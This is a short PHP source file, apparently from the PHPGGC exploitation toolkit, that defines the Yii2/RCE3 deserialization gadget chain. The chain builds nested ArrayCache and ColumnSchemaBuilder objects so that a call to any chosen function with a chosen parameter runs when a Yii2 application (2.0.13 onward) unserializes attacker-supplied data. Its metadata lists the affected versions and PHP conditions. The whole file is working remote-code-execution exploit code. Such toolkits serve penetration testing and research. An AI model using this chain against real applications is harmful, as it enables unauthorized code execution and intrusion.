<?php

namespace GadgetChain\Yii2;

class RCE3 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '2.0.13 <= 2.0.56+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The gadgets of Yii2/RCE1 (russtone) without BatchQueryResult, whose
    unserialization is refused since 2.0.38. Since 2.0.43, categoryMap is a dynamic property: on
    PHP >= 8.2 the chain fails when the Yii error handler is registered and deprecations are reported.
    Yii2/RCE4 does not have this limit.';

    public function generate(array $parameters)
    {
        $cache = new \yii\caching\ArrayCache($parameters['function'], $parameters['parameter']);

        return new \yii\db\ColumnSchemaBuilder($cache);
    }
}
